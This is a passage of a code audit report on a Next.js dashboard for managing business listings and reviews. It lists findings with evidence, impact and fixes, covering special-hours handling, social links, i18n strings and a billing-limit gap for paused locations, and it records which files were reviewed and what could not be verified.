- Evidence: `averageRating` is `locations.averageRating` (from Google), while `totalCount` is the count of stored rows (app/data/reviews.ts:153-160, 186-189). When Google withholds reviews, the card can show "4.6 · 0 reviews". `seen_all_reviews` uses `stats.totalCount` inside a filtered list.
- Fix: show `location.totalReviewCount` next to Google's average, and use `filteredCount` for the end message.
- Confidence: confirmed.

#### T1-REV-11 · low · Raw server error strings are shown to users (English, sometimes internal)

- File: reviews-list.tsx:74 `{error}`; reviews-client.tsx:253, 262; batch-publish-dialog.tsx:85-88; star-only-group.tsx:73; use-review-reply-delete.ts:37; use-infinite-reviews.ts:86-89, 129 (hardcoded `"Failed to fetch reviews"`, `"Unknown error"`); generate-error-alert.tsx:26
- Evidence: lib/safe-action.ts:376-377 passes `error.message` through unchanged. triggerBatchReplyAction returns an English `message` that is shown in a toast.
- Impact: Arabic users get English text, and internal messages (such as "Google account not found") reach the UI.
- Fix: return error codes and map them to i18n keys.
- Confidence: confirmed; exactly which messages leak depends on lib/safe-action, which is another part's scope.

#### T1-REV-12 · low · Batch-generated drafts may not show up: one fixed 3-second refresh, no polling, timer never cleared

- File: reviews-client.tsx:252-258 `setTimeout(() => refresh(), 3000)`
- Impact: AI generation often takes longer than 3 seconds, so no drafts appear and the user may regenerate them, spending AI quota again.
- Fix: poll with a limit until the drafts appear, and clear the timer on unmount.
- Confidence: confirmed by code; timing not measured.

#### T1-REV-13 · info · Hardcoded user-visible strings and raw colours

- page.tsx:29-32: static English metadata.
- reviews-client.tsx:398: `"Your Business"`.
- template-builder.tsx:120-128 and template-builder-content.tsx:55-70: English fallbacks.
- share-tab.tsx:67, 75, 83: `WhatsApp`/`Email`/`SMS`.
- use-review-link-actions.ts:130: `Review Poster - `.
- poster-preview.tsx:264, 273: `NNH AI Studio`, `nnh.ae • Smart Reviews`.
- reviews-selection-bar.tsx:132: shows `t("cancel")` as the publish button label while publishing.
- batch-publish-dialog.tsx:146-149: fake progress with a fixed `current: 1`.
- live-mobile-preview.tsx:88, 104, 141-152: raw colours (`bg-[#eef2f7]`, amber/blue) instead of tokens.

#### T1-REV-14 · info · Dead code: the full (non-compact) review card path

- Files: review-card-new/review-card-full.tsx (145 lines), review-card-header.tsx (69), review-reply-display.tsx (27), review-card-actions.tsx (114); the branch in review-card-new.tsx:104-129.
- Evidence: `ReviewCardNew` is rendered only from reviews-list.tsx with `compact={true}`, and nothing else imports these files. Returned values that no caller uses: `toggleReviewSelection` and `hasLoaded`.
- Fix: delete them (about 355 lines), per AGENTS.md §3.

#### T1-REV-15 · info · page.tsx loader: wasted and unscoped queries, plus a waterfall

- File: page.tsx:57-79
- Evidence: `Promise.all` runs even when the triage result is null (not the owner). The `googleAccounts.status` query filters only by location id, not by user. Nothing leaks, because `notFound()` follows, but it adds an extra sequential round trip.
- Fix: return early when `triage === null`, and scope the status query by `profileId`.

## REV · Verified OK

- Tenant isolation: getReviewTriage, getLocation, getLocationReviews and getLocationReviewStats each check the session and join on `google_accounts.profileId = userId` before reading. The page calls notFound() when any of them returns null, and the layout validates the UUID and calls getLocation.
- Every action used from this folder checks ownership: getReviewsPageAction, triggerBatchReplyAction (also checks that the review ids belong to the location), postReply (verifyReviewOwnership), publishReplyDraftsAction, postBulkThanksAction (max 50, re-filtered in the DB), generateAIResponse (with assertQuota), updateAutoReplyPreferences (with assertFeature("autoReply") on enable), getUnrepliedReviewsForAutoReply, optimizeTemplateAction, useReviewTemplateAction.
- AI gating: single drafts are limited by the server-side quota; the batch job is trimmed to the remaining allowance in Inngest; auto_post requires the autoReply feature; negative reviews become drafts.
- Bounded lists: page size 20 (Zod max 100); star-only rows ≤ BULK_THANKS_MAX; top templates limited to 3.
- No dangerouslySetInnerHTML or markdown rendering. Review, reply, AI and template text all render as React text. The print window writes React-rendered outerHTML and escapes the name. Logo and review link go through sanitizeUrl.
- Double submit: the post-reply button disables while loading; batch generate/publish, bulk thanks, delete reply and template save buttons are disabled while pending; postReply also refuses to post the same text twice.
- The auto-reply toggle and scope change roll back on failure. The debounce timer is cleaned up. No setInterval, console.\*, or `any`.
- i18n audit script passes for all namespaces used (en and ar).
- `/dashboard/` is disallowed in robots.ts.

## REV · Files reviewed

(relative to app/(dashboard)/dashboard/locations/[id]/reviews/; all read fully)

- page.tsx — 213; reviews-client.tsx — 442; reviews-loading.tsx — 109; \_types.ts — 128
- \_hooks/use-infinite-reviews.ts — 285; \_hooks/use-review-selection.ts — 192
- \_components/batch-publish-dialog.tsx — 160; expired-google-banner.tsx — 52; reviews-dialogs.tsx — 161; reviews-list.tsx — 176; reviews-selection-bar.tsx — 149; reviews-side-column.tsx — 226; reviews-toolbar.tsx — 151; reviews-verdict-card.tsx — 108; star-only-group.tsx — 206
- reply-flow/live-mobile-preview.tsx — 184; selected-reviews-bar.tsx — 92; template-builder.tsx — 381; template-builder-actions.ts — 95; template-builder-content.tsx — 160; template-builder-preview.tsx — 171; template-builder-routing.tsx — 142; template-builder-schema.ts — 299; template-builder-variables.tsx — 100
- ai-reply-dialog/: ai-reply-dialog.tsx — 201; applied-template-notice.tsx — 57; generate-error-alert.tsx — 42; generating-indicator.tsx — 26; reply-dialog-footer.tsx — 51; reply-editor.tsx — 59; reply-path-cards.tsx — 97; review-context-card.tsx — 39; use-reply-composer.ts — 244
- auto-reply-settings/: auto-reply-header.tsx — 92; auto-reply-info-callout.tsx — 16; auto-reply-preview-card.tsx — 41; auto-reply-scope-selector.tsx — 120; auto-reply-settings-helpers.ts — 61; auto-reply-settings.tsx — 115; auto-reply-stats-cards.tsx — 39; auto-reply-upgrade-banner.tsx — 34; unreplied-reviews-dialog.tsx — 133; use-auto-reply-settings.ts — 360
- get-review-link-dialog/: get-review-link-dialog.tsx — 145; link-unavailable-dialog.tsx — 44; poster-download-actions.tsx — 38; poster-marketing-card.tsx — 18; poster-preview.tsx — 280; poster-style-picker.tsx — 41; poster-styles.ts — 47; poster-tips-card.tsx — 23; share-tab.tsx — 111; use-review-link-actions.ts — 172
- review-card-new/: delete-reply-confirm-dialog.tsx — 55; ready-reply-block.tsx — 76; review-card-actions.tsx — 114; review-card-comment.tsx — 75; review-card-compact.tsx — 278; review-card-full.tsx — 145; review-card-header.tsx — 69; review-card-helpers.ts — 50; review-card-new.tsx — 130; review-reply-display.tsx — 27; use-review-reply-delete.ts — 52
- template-manager-dialog/: delete-confirm-dialog.tsx — 55; template-list.tsx — 76; template-manager-dialog.tsx — 126; template-row-helpers.ts — 28; template-row.tsx — 189; use-template-manager.ts — 135
- template-selector/: recommended-template-banner.tsx — 169; selector-notices.tsx — 52; starter-templates-section.tsx — 172; suggested-template-card.tsx — 126; template-library-menu.tsx — 132; template-selector-header.tsx — 92; template-selector-helpers.ts — 135; template-selector.tsx — 176; use-template-labels.ts — 31; use-template-recommendations.ts — 211
- Total: 80 files, 10,104 lines.

## REV · Could not verify

- No live run: T1-REV-1, T1-REV-3 and T1-REV-4 are confirmed from code only.
- The T1-REV-11 message contents depend on lib/safe-action.ts:388-416 (another part's scope).
- Whether a `review_drafts` row is closed when a brief draft is posted through the single-reply dialog (lib/reviews/execute-post-reply).
- Offset pagination has no unique tiebreaker (app/data/reviews.ts:56-77), so rows with the same `reviewDate` may be duplicated or skipped across pages; not tested against real data.

# Part PROF

# PROF — app/(dashboard)/dashboard/locations/[id]/profile audit

Repo: /Users/nabel/.friday/worktrees/nnh-ai-studio-6124192d @ cfb4b8e6. Read-only review. Paths below are relative to `app/(dashboard)/dashboard/locations/[id]/profile/` unless they start with `lib/`, `app/actions/`, `app/data/`.

## PROF · Findings

#### T1-PROF-1 · high · Closed special-hours days are read as open and overwritten to "open 09:00–17:00" on Google by any hours save

- File: `_components/hours-section/hours-helpers.ts:69-80`, `_components/hours-section/use-hours-state.ts:161-169`, `_components/hours-section/special-hours-list.tsx:30`
- Evidence:
  - Sync stores Google's raw `specialHourPeriods` objects as-is: `lib/inngest/functions/sync-locations.ts:544-546` `specialHours: (loc as GoogleLocationFromAPI).specialHours?.specialHourPeriods ?? null`. Google's SpecialHourPeriod field is `closed`, not `isClosed` (the local type at sync-locations.ts:151 says `isClosed`, but the object is stored unmapped). The patch builder itself accepts both shapes, proving both exist in the DB: `lib/google/location-patch.ts:77` `const closed = period.closed === true || period.isClosed === true;`
  - The editor only reads `isClosed` and fills missing times with 9–17: `hours-helpers.ts:76-78` `isClosed: sh.isClosed ?? false, openTime: \`${(sh.openTime?.hours ?? 9)...\`, closeTime: \`${(sh.closeTime?.hours ?? 17)...\``
  - Every hours save sends the whole special list back: `use-hours-state.ts:162-168` `const special = internalToSpecialHours(specialDays); ... specialHours: ... special`. `buildSpecialHoursPatch` normalizes current `{closed:true}` vs new open 9–17 → `changed` → PATCH `specialHours` to Google.
  - View mode also misreads it: `special-hours-list.tsx:30` `const isClosed = special.isClosed === true;` → renders `" - -"`; `lib/profile/opening-hours.ts:326` (`currentSpecialHours.isClosed === true`) reports a closed holiday as open (openTime missing → 00:00–24:00 → "open_24_hours").
- Impact: An owner who edits only Monday's regular hours silently turns every synced holiday closure (e.g. Eid, New Year) into "Open 9 AM–5 PM" on the live Google listing. Customers are sent to a closed venue. The profile UI also shows those days as open.
- Fix: Map Google `closed` → `isClosed` at sync (sync-locations.ts:544) and also read `sh.closed === true || sh.isClosed === true` in `specialHoursToInternal`, `SpecialHoursList`, `getCurrentHoursStatus` and `command-center-card/helpers.ts:19`. Consider only sending `specialHours` when the special list was actually edited.
- Confidence: confirmed in code. Final proof: one `locations.special_hours` row synced from Google containing `"closed": true`.

#### T1-PROF-2 · medium · Multi-day special-hours ranges are cut down to their first day on save

- File: `_components/hours-section/hours-helpers.ts:69-95`
- Evidence: `specialHoursToInternal` keeps only `sh.startDate` (`date: \`${sh.startDate.year}-...\``) and drops `endDate`; `internalToSpecialHours`writes`endDate: { year, month, day }` = start day. Google periods can span ranges (`lib/profile/opening-hours.ts:319-322`already handles`endDate`).
- Impact: A synced range such as 24 Dec–2 Jan becomes 24 Dec only after any hours save; the other days fall back to regular hours on Google.
- Fix: Carry `endDate` through `SpecialDay` (add an end-date input or at least preserve it untouched), or skip sending unchanged special periods.
- Confidence: confirmed in code.

#### T1-PROF-3 · high · Attributes editor opens on the "missing" filter, so an attribute disappears as soon as it is edited (menu-link URL input loses focus after the first keystroke)

- File: `page.tsx:120`, `_components/attributes/group-filters.ts:48-58`, `_components/attributes/use-attributes-state.ts:232-236`
- Evidence: `page.tsx:120` `initialFilter="missing"`. `filterGroups` recomputes "set" from the _modified_ value: `const curVal = getCurrentValue(metadata, value); const isSet = isAttributeConfigured(metadata, curVal); ... (activeFilter === "missing" && !isSet)`. `getCurrentValue` returns the pending modification (use-attributes-state.ts:132-135). For URL, `isAttributeConfigured` is true once `currentValue.trim() !== ""`.
- Impact: The "Add your menu link" gap (gap-marks.tsx:20 → `attribute-url_menu`) focuses the URL input; typing one character marks it set, the row is filtered out and the input unmounts. Users cannot type a URL without first switching to "All". Yes/No attributes also vanish when clicked, so users cannot see or correct what they just chose.
- Fix: Compute the missing/set filter from the saved value (`getInitialValue(metadata, value)`) or keep rows that are in `modifiedAttributes` visible until saved.
- Confidence: confirmed in code (not reproduced in the browser).

#### T1-PROF-4 · medium · "Remove" on a social link does not remove it (UI re-adds it, or Google keeps it while the app says saved)

- File: `_components/social-profiles-editor/use-social-profiles.ts:112, 162-166`
- Evidence: `const profiles = { ...attributeProfiles, ...value };` and `handleRemove` does `delete newProfiles[platformId]; onChange(newProfiles);`. If the link came from Google attributes it is merged straight back from `attributeProfiles`, so the row reappears. If it was only in the DB value, the save payload simply lacks the key; `lib/google/social-attributes.ts:75-83` builds `attributeMask` only from keys present (`hasOwnProperty.call(socialProfiles, platform)`), so Google is not cleared, while `lib/google/location-patch.ts:415` writes the key-less object to the DB and the toast says "saved to Google".
- Impact: Owners cannot remove an old/wrong social link; DB and Google diverge until the next sync re-adds it.
- Fix: In `handleRemove` set `[platformId]: null` instead of deleting the key (null overrides the merge and puts the attribute in the mask so Google clears it).
- Confidence: confirmed in code.

#### T1-PROF-5 · medium · Unsaved edits are dropped without warning when the editor is closed, another row is opened, or a warning row inside the same section is clicked

- File: `profile-client.tsx:159-189, 238-261`; `_components/hub/details-accordion.tsx:108-110`; `_components/attributes/use-attributes-state.ts:115-125`
- Evidence: Only the open section is rendered (`renderSection={(key) => open !== null && ... ? body(open) : null}`); `SectionBody key={cur.nonce}` and `fixInPlace` sets `nonce: Date.now()`, so clicking a GapCard inside the open section remounts the editor and resets its local form state. `EditorPanel onClose={() => setOpen(null)}` has no dirty check. The attributes editor's only guard is `beforeunload`, which does not fire when the accordion row is toggled.
- Impact: Typed phone/website/description/hours edits and pending attribute changes are silently lost.
- Fix: Keep a dirty flag per section and confirm before closing/switching; or keep the nonce stable when the gap belongs to the already-open section.
- Confidence: confirmed in code.

#### T1-PROF-6 · medium · Branding section reads a different logo/cover source than uploads write, so it shows "Logo missing" after a successful upload

- File: `_components/branding-section.tsx:70-73`
- Evidence: `const logoUrl = data.metadata?.logoUrl ?? ""; const coverUrl = data.metadata?.coverUrl ?? "";`. The upload it hosts (`components/locations/media-uploader.tsx:123` → `uploadBrandingPhotoAction`) writes the `locations.logo_url` / `cover_url` columns (`app/actions/media.ts:165-171` `.set({ ...(category === "LOGO" ? { logoUrl: googleUrl } : { coverUrl: googleUrl }) })`), not `metadata`. The place card uses `facts.logoUrl ?? location.logoUrl` (page.tsx:103-104) and completeness uses all three sources (`lib/profile/completeness.ts:334`). `useProfileData` keeps `useState(initialData)` so even `router.refresh()` does not update it.
- Impact: Contradictory status on the same page (place card shows the logo, Branding says missing, gap may be gone); owners re-upload.
- Fix: Pass the same resolved `logoUrl`/`coverUrl` the place card uses (facts) into `BrandingSection`.
- Confidence: confirmed in code.

#### T1-PROF-7 · low · Profile client state never re-syncs with server data after save/refresh

- File: `hooks/use-profile-data.ts:152, 217-221`
- Evidence: `useState<ProfileData | null>(initialData ?? null)` ignores new `initialData` after `router.refresh()`; on save it merges the raw user input `{ ...prev, ...updates }`. Server normalizes phone (libphonenumber, `lib/google/location-patch.ts:150`) and website (`https://` prefix, `profile-changes-schema.ts:62-75`).
- Impact: Place card/editors show the un-normalized value or stale values (e.g. a sync that ran meanwhile) until a full reload, while gap/verdict cards (server props) do refresh — the two halves of the page can disagree.
- Fix: Reset `data` when `initialData` changes (key the client on a server version/updatedAt, or `useEffect` on `initialData`).
- Confidence: confirmed in code.

#### T1-PROF-8 · low · Website row shows as complete with an empty link when there is no website

- File: `_components/basic-info-section.tsx:142, 151, 315-330`
- Evidence: `const safeWebsiteUrl = sanitizeUrl(data.websiteUrl); ... const hasSafeWebsiteUrl = safeWebsiteUrl !== "";`. `sanitizeUrl` returns `null`, never `""` (`lib/utils.ts:22-29`), so it is always true: renders `<a href={undefined}>{undefined}</a>` and `isComplete` (green check) instead of "Not set".
- Fix: `const hasSafeWebsiteUrl = safeWebsiteUrl !== null;`
- Confidence: confirmed in code.

#### T1-PROF-9 · low · Social link hrefs rendered without sanitizeUrl; server accepts any string

- File: `_components/social-profiles-editor/platform-row.tsx:105-117`
- Evidence: `<a href={url} target="_blank" ...>` with the raw stored value. Server schema: `socialProfiles: z.record(z.string(), z.string().nullable())` (`lib/profile/profile-changes-schema.ts:89`), and the DB gets it verbatim (`location-patch.ts:415`); the client-side `platform.pattern` check is the only validation. `social-section.tsx:159` does use `sanitizeUrl`, this component does not.
- Impact: Project rule violation; a non-http value saved via a direct action call is stored and rendered as a link. React 19 blocks `javascript:` hrefs and only the owner can write it, so practical risk is low. Also, a non-http value is excluded from the Google body but included in the mask (social-attributes.ts:92), so Google clears the link while the DB keeps the junk value.
- Fix: `href={sanitizeUrl(url) ?? undefined}`; validate social URLs server-side (http(s) only) in `profileChangesSchema`.
- Confidence: confirmed in code.

#### T1-PROF-10 · low · Hardcoded / non-localized user-visible strings and a mislabeled control

- File / Evidence:
  - `_components/social-profiles-editor/use-social-profiles.ts:146` `setError(\`Please enter a valid ${platform.name} URL\`)` — English only.
  - `_components/hours-section/hours-helpers.ts:25-47` `formatTime` builds `AM/PM` in English; `formatDate` uses `"en-US"` regardless of locale (Arabic UI shows English dates/times).
  - `_components/hours-section/hours-constants.ts:26,39` template names `"9-5"`, `"24/7"` shown as button text and in the toast (`use-hours-state.ts:132`).
  - `page.tsx:24-27` metadata `title: "Profile | NNH AI Studio"`, description in English only.
  - `_components/media/upload-dialog/upload-queue-item.tsx:57` literal `KB`.
  - `_components/media/upload-dialog/use-upload-queue.ts:107-109,173-176` shows raw `err.message` (e.g. resize-image.ts:63,96 "Failed to load image file", "Could not initialize 2D canvas context"; server error text) to the user.
  - `_components/hours-section/day-row.tsx:82` and `special-hours-editor.tsx:113` give the close-time select the aria-label `t("closed")` ("Closed") instead of a "closes" label.
- Fix: Move to `messages/en.json` + `ar.json` keys; format with `useFormatter`/`Intl` using the active locale; map unknown errors to a translated fallback.
- Confidence: confirmed in code.

#### T1-PROF-11 · low · Photo upload/delete does not refresh server-computed completeness, gaps and place-card photos

- File: `_components/media/media-client.tsx:51-53, 67-78`
- Evidence: Only local `setMediaList` is updated; no `router.refresh()`. `photoCount`, `completeness.gaps` (photos/photos_few) and `facts.photoUrls` come from server props in `page.tsx:105-112`.
- Impact: After uploading the missing photos, the "Add photos" gap, verdict percentage and place-card thumbnails stay stale until reload.
- Fix: Call `router.refresh()` after a successful upload/delete.
- Confidence: confirmed in code.

#### T1-PROF-12 · low · Upload rejects originals over 5 MB before resizing them

- File: `_components/media/upload-dialog/resize-image.ts:48-54`
- Evidence: `if (file.size > MAX_ALLOWED_BYTES) throw new ResizeImageError("error_too_large", ...)` runs before the canvas downscale to 2048 px / JPEG 0.85, which would bring most phone photos well under 5 MB. `accept="image/jpeg,image/png,image/webp"` (upload-drop-zone.tsx:66) also excludes HEIC.
- Impact: Ordinary 6–12 MB phone photos fail with "exceeds 5MB" though the resizer exists to fix exactly that.
- Fix: Apply the 5 MB limit to the resized output only (already checked at lines 111-116); optionally cap input at a larger safety size (e.g. 30 MB).
- Confidence: confirmed in code.

#### T1-PROF-13 · low · Search results can be overwritten by a slower, older request

- File: `_components/category-search.tsx:62-99`; `_components/location-section/use-location-section.ts:42-91`
- Evidence: Both set results from whatever `searchCategoriesAction` / `searchPlacesAction` call resolves last, with no request id / cancelled flag.
- Impact: The list can show results for an earlier query; a user can pick the wrong category/area.
- Fix: Track the latest query (ref) and ignore stale responses.
- Confidence: confirmed in code (race, not reproduced).

#### T1-PROF-14 · low · Time zone and "today" assumptions

- File: `_components/hours-section/hours-helpers.ts:50-52`; `_components/hours-section/use-hours-state.ts:137`; `_components/hours-section/hours-section.tsx:61-64`
- Evidence: `isTodayInTimeZone(day, "Asia/Dubai")` and `getCurrentHoursStatus(...)` default `"Asia/Dubai"` for every location; `addSpecialDay` uses `new Date().toISOString().split("T")[0]` (UTC date → yesterday in UAE between 00:00 and 04:00).
- Impact: Wrong open/closed status and "today" highlight for non-UAE locations (the app supports SA/EG/etc. region codes); new special day defaults to the wrong date after midnight.
- Fix: Use the location's time zone (derive from region/lat-lng or store it); build the default date in that zone.
- Confidence: confirmed in code.

#### T1-PROF-15 · low · Hours editor has no client validation; server never returns `invalid` for hours

- File: `_components/hours-section/hours-helpers.ts:83-95`, `_components/hours-section/use-hours-state.ts:161-173`
- Evidence: Clearing the date input gives `"".split("-").map(Number)` → `[0]` → `month/day undefined` → Zod rejects the whole action with a generic error. Duplicate dates, open==close and overlapping periods pass straight to Google; `buildLocationPatch` (`lib/google/location-patch.ts:371-387`) never returns `field: "regularHours"|"specialHours"`, so `save.invalid_hours` (use-profile-data.ts:248-249) is dead and users see Google's raw English message via `save.rejected`.
- Fix: Validate dates/periods in `useHoursState.handleSave` (and in `buildRegularHoursPatch`/`buildSpecialHoursPatch`) and return `invalid` with the field.
- Confidence: confirmed in code.

#### T1-PROF-16 · low · Profile page render waits on Google search-keywords (up to 4 s) and duplicates queries

- File: `page.tsx:63-80`
- Evidence: `Promise.all([... getCategorySuggestions(locationId)])`; `app/data/category-suggestions.ts:20,25-28` races `getSearchKeywords` against a 4000 ms timeout and loads the full `google_categories` `en` catalogue with no limit each request. `page.tsx:74-78` also re-selects `locations.attributes`, which `getProfileCompleteness` (app/data/profile-completeness.ts:79-84) and `getCategorySuggestions` already select (3× same row). `page.tsx:67-72` / `74-78` query by `locationId` with no user filter (results are discarded when `getProfileCompleteness` returns null, so no leak, but it bypasses the DAL ownership convention).
- Impact: Slow TTFB for the whole Profile tab when Google is slow; avoidable DB load.
- Fix: Stream suggestions in a `<Suspense>` boundary (or load client-side), reuse the attributes from `getProfileCompleteness`, and move the account-status lookup into an ownership-checked loader.
- Confidence: confirmed in code (timing not measured).

#### T1-PROF-17 · info · Type escapes and small cleanup

- `_components/attributes/use-attributes-state.ts:206` `attributes: payload as never`; `_components/attributes/use-attr-translations.ts:10` `t(key as never, values as never)` — bypass type checking of the action input and translation keys.
- `_components/attributes/attributes-client.tsx:164-171` builds a new `Map` on every render for every group card.
- `profile-client.tsx:96-99` `window.setTimeout` in the hash effect is not cleared on unmount.
- `_components/description-section.tsx:121-125` AI generation replaces whatever the user typed in the textarea without confirmation.

## PROF · Verified OK

- Server-side ownership before data loads: `page.tsx` → `getProfileCompleteness` → `getLocation` (`app/data/locations.ts:451-491`) checks auth + joins by owner; `getLocationMedia` (`app/data/media.ts:37-55`) joins `profiles.id = userId`; `getCategorySuggestions` calls `getLocation` first. Page calls `notFound()` when either is null; layout also validates UUID and `getLocation`.
- `saveProfileChanges` (`app/actions/profile-save.ts`): `createSafeAction`, Zod schema, `verifyLocationOwnership` before `applyProfileChanges`; DB written only after Google accepts (`lib/profile/apply-profile-changes.ts:209-218`).
- Phone validated server-side with libphonenumber (`lib/google/location-patch.ts:150`); website normalized + `z.string().url()`; description ≤750; title 1–100; additional categories ≤9.
- Attribute writes: `updateLocationAttributes`/`getGroupedAttributes`/`getGoogleSuggestedAttributes`/`getLocationAttributesAction` all `createSafeAction` + `verifyLocationOwnership`; URL attributes restricted to http(s) server-side (`app/actions/attributes.ts:610-626`); attribute names normalized (`lib/google/attributes-patch.ts:38-46`).
- Media: `uploadPhotoToGoogle`, `deletePhoto`, `uploadBrandingPhotoAction` verify ownership; server action body limit 8 MB covers the 5 MB base64 payload; object URLs revoked on remove/close; grid/lightbox use `sanitizeUrl` and `isProxiedImageHost`.
- AI description: `generateDescription` calls `assertFeature(user.id, "descriptionOptimizer")` and `verifyLocationOwnership` (not only the client `canOptimizeDescription` flag).
- Effects cleanup: lightbox keydown listener + body overflow restored; gap-marks interval/timeout/classes cleaned; social attributes fetch has a `cancelled` flag; attributes `beforeunload` listener removed.
- No `dangerouslySetInnerHTML`, `console.*`, `any`, or `eslint-disable` in the folder. Every literal `t("...")` key used in the folder exists in both `messages/en.json` and `messages/ar.json` (checked with a script; dynamic template keys spot-checked: `profile_page.gaps.*`, `media_tab.error_*`).
- JSON-LD / schema generator: there is none in this folder (no `application/ld+json`, no schema.org output); the generator lives in `lib/assistant/reports/local-business-schema.ts` and `[id]/_components/chat/*schema-report-body.tsx`, outside PROF scope.

## PROF · Files reviewed

- page.tsx — 134 lines — read fully
- profile-client.tsx — 265 lines — read fully
- loading.tsx — 56 lines — read fully
- hooks/use-profile-data.ts — 282 lines — read fully
- \_components/index.ts — 6 lines — read fully
- \_components/basic-info-section.tsx — 334 lines — read fully
- \_components/description-section.tsx — 316 lines — read fully
- \_components/section-wrapper.tsx — 135 lines — read fully
- \_components/social-section.tsx — 224 lines — read fully
- \_components/branding-section.tsx — 173 lines — read fully
- \_components/category-search.tsx — 212 lines — read fully
- \_components/category-suggestion-chips.tsx — 45 lines — read fully
- \_components/hub/sections.ts — 55 lines — read fully
- \_components/hub/details-accordion.tsx — 117 lines — read fully
- \_components/hub/editable-part.tsx — 55 lines — read fully
- \_components/hub/editor-panel.tsx — 44 lines — read fully
- \_components/hub/gap-card.tsx — 27 lines — read fully
- \_components/hub/gap-marks.tsx — 81 lines — read fully
- \_components/hub/gaps-column.tsx — 52 lines — read fully
- \_components/hub/place-card.tsx — 254 lines — read fully
- \_components/hub/render-section.tsx — 92 lines — read fully
- \_components/hub/section-body.tsx — 37 lines — read fully
- \_components/hub/verdict-card.tsx — 48 lines — read fully
- \_components/hours-section/day-row.tsx — 124 lines — read fully
- \_components/hours-section/hours-constants.ts — 50 lines — read fully
- \_components/hours-section/hours-helpers.ts — 96 lines — read fully
- \_components/hours-section/hours-section.tsx — 154 lines — read fully
- \_components/hours-section/hours-status-card.tsx — 43 lines — read fully
- \_components/hours-section/regular-hours-editor.tsx — 49 lines — read fully
- \_components/hours-section/special-hours-editor.tsx — 132 lines — read fully
- \_components/hours-section/special-hours-list.tsx — 53 lines — read fully
- \_components/hours-section/time-select.tsx — 47 lines — read fully
- \_components/hours-section/use-hours-state.ts — 202 lines — read fully
- \_components/hours-section/weekly-hours-grid.tsx — 77 lines — read fully
- \_components/location-section/address-info-box.tsx — 35 lines — read fully
- \_components/location-section/location-helpers.ts — 44 lines — read fully
- \_components/location-section/location-section.tsx — 173 lines — read fully
- \_components/location-section/service-area-editor.tsx — 149 lines — read fully
- \_components/location-section/suggested-areas.ts — 42 lines — read fully
- \_components/location-section/use-location-section.ts — 167 lines — read fully
- \_components/social-profiles-editor/add-platform-tile.tsx — 107 lines — read fully
- \_components/social-profiles-editor/platform-row.tsx — 147 lines — read fully
- \_components/social-profiles-editor/social-platforms.tsx — 94 lines — read fully
- \_components/social-profiles-editor/social-profiles-editor.tsx — 118 lines — read fully
- \_components/social-profiles-editor/types.ts — 10 lines — read fully
- \_components/social-profiles-editor/use-social-profiles.ts — 193 lines — read fully
- \_components/attributes/attribute-group-card.tsx — 147 lines — read fully
- \_components/attributes/attribute-helpers.ts — 216 lines — read fully
- \_components/attributes/attribute-item.tsx — 201 lines — read fully
- \_components/attributes/attributes-client.tsx — 208 lines — read fully
- \_components/attributes/attributes-header-stats.tsx — 96 lines — read fully
- \_components/attributes/attributes-sticky-save-bar.tsx — 107 lines — read fully
- \_components/attributes/google-suggestions-card.tsx — 230 lines — read fully
- \_components/attributes/group-classification.ts — 193 lines — read fully
- \_components/attributes/group-filters.ts — 89 lines — read fully
- \_components/attributes/types.ts — 33 lines — read fully
- \_components/attributes/use-attr-translations.ts — 11 lines — read fully
- \_components/attributes/use-attributes-state.ts — 289 lines — read fully
- \_components/attributes/use-google-suggestions.ts — 225 lines — read fully
- \_components/attributes/utils.ts — 3 lines — read fully
- \_components/media/types.ts — 30 lines — read fully
- \_components/media/category-filter.tsx — 60 lines — read fully
- \_components/media/delete-dialog.tsx — 64 lines — read fully
- \_components/media/lightbox.tsx — 273 lines — read fully
- \_components/media/media-client.tsx — 209 lines — read fully
- \_components/media/media-grid.tsx — 120 lines — read fully
- \_components/media/upload-dialog/resize-image.ts — 129 lines — read fully
- \_components/media/upload-dialog/upload-constants.ts — 16 lines — read fully
- \_components/media/upload-dialog/upload-dialog.tsx — 142 lines — read fully
- \_components/media/upload-dialog/upload-drop-zone.tsx — 81 lines — read fully
- \_components/media/upload-dialog/upload-queue-item.tsx — 150 lines — read fully
- \_components/media/upload-dialog/upload-types.ts — 24 lines — read fully
- \_components/media/upload-dialog/use-upload-queue.ts — 210 lines — read fully

(73 files, 8906 lines.)

## PROF · Could not verify

- T1-PROF-1 end to end: did not query the production DB to show a stored special-hours row with Google's `closed: true` (kept the audit read-only on code). Code paths and the dual-format handling in `location-patch.ts:77` are the evidence.
- T1-PROF-3 / T1-PROF-5 were not reproduced in a running app (no dev server started); confirmed by reading the render/filter logic.
- `pnpm i18n:audit` failed to run (`ERR_MODULE_NOT_FOUND` via tsx); used a small script to check literal keys instead. Dynamic template keys (`t(\`sections.${key}\`)`, `t(gap.why)`, `suggestion_reason.attribute.\*`) were only spot-checked.
- `searchCategoriesAction` is a `createPublicAction` (app/actions/search.ts:25) used by the category picker; rate limiting/cost of that public action belongs to the actions audit and was not traced.
- `components/locations/media-uploader.tsx` (branding uploader) internals beyond the action call and `router.refresh()` were not reviewed (outside the folder).

# Part LOC

# LOC audit — app/(dashboard)/dashboard/locations/[id]/ (root files + insights, posts, overview, listings, attributes, audit, media)

Commit cfb4b8e6. Read-only review. Paths below are relative to repo root; `[id]` = `app/(dashboard)/dashboard/locations/[id]`.

## LOC · Findings

#### T1-LOC-1 · high · Paused locations (over plan limit) are blocked only by the layout UI; every server action still works for them

- File: `[id]/layout.tsx:74-129`; gate it relies on: `lib/safe-action.ts:81-101`
- Evidence: layout does `const isPaused = location.pausedAt !== null;` and only swaps `children` for a "paused" card. The shared action gate `verifyLocationOwnership` ("The one gate of every location action", safe-action.ts:81) checks ownership and `isLiveOnGoogle` but never `pausedAt`. `grep -rln pausedAt app/actions` returns only `location-settings.ts` (resume logic). `app/actions/insights.ts` uses its own `verifyLocationOwnership(db, user.id, locationId)` with no pause check either. Pausing is the plan location limit (`lib/locations/pause.ts` selectLocationsToPause by `getMaxLocations`).
- Impact: a user who downgrades (or exceeds the location limit) keeps full write access to paused locations by calling the server actions directly (action IDs ship in the client bundle): `publishPost`, `generatePostDraft`/`improvePostDraft`, `deletePost`, `setListingStatusAction`, `getInsightsPerformance` with `forceRefresh` (Google API), keyword prefs. Billing limit is UI-only. Also, Next.js renders child page segments independently of whether the layout outputs `children`, so the page data loaders (Google performance fetches etc.) still run for paused locations (needs verification in a running app; the action bypass is confirmed by code).
- Fix: in `lib/safe-action.ts` `verifyLocationOwnership`, also select `pausedAt` and throw a `UserFacingError` (e.g. LOCATION_PAUSED) unless an `allowPaused` option is passed (resume/settings/read-only flows). Mirror in `app/actions/insights.ts` local helper. Optionally have pages check `location.pausedAt` themselves.
